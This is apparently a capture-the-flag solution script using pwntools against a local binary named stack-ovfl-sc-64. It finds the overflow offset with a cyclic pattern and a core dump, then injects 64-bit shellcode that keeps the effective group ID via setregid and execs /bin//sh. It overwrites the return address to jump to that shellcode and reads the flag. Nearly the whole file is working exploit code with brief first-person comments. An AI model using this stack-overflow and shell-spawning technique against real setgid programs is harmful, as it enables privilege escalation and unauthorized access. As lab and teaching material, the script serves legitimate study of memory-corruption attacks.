from pwn import *
import os, re

context.arch = 'amd64'
DEBUG = False
elf = ELF('./stack-ovfl-sc-64')

# I start by running the program with a 'cyclic' pattern of 1000 bytes.
#   This pattern helps me identify exactly where the program crashes
#   so I can calculate the distance to the return address automatically.

io = elf.process(env={}, setuid=False)
io.sendline(cyclic(1000, n=8))
io.wait()
core = io.corefile

# I use the core dump to find the start of my buffer on the stack.
#   By checking the 'fault_address' where the CPU tried to jump, I use
#   cyclic_find to determine the exact offset needed for the overflow.

buffer_address = core.stack.find(cyclic(50, n=8))
fault_address = core.fault_addr
offset = cyclic_find(fault_address, n=8)
os.unlink(core.path)

if DEBUG:
    context.log_level = 'DEBUG'
    context.terminal = ['tmux', 'splitw', '-h']
    io = gdb.debug(elf.path, env={})
else:
    io = elf.process(env={})

# I defined the 64-bit shellcode to get the EGID, set the privileges,
#   and execute the shell.

shellcode = asm('''
    .att_syntax
    .att_mnemonic
    
    push $108
    pop %rax
    syscall

    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall

    xor %rdx, %rdx
    push %rdx
    movabs $0x68732f6e69622f2f, %rbx
    push %rbx
    
    mov %rsp, %rdi
    xor %rsi, %rsi
    push $59
    pop %rax
    syscall
''')

# I constructed the payload by placing the shellcode at the start,
#   padding it out to the calculated offset with 'A's, and then
#   appending the buffer address in 64-bit format (p64).

payload = shellcode
payload += b'A' * (offset - len(shellcode))
payload += p64(buffer_address)

# I send the payload to the program once it asks for the name.
#   This overwrites the return address with the buffer address,
#   redirecting execution to my shellcode.

io.sendlineafter(b'name: \n', payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
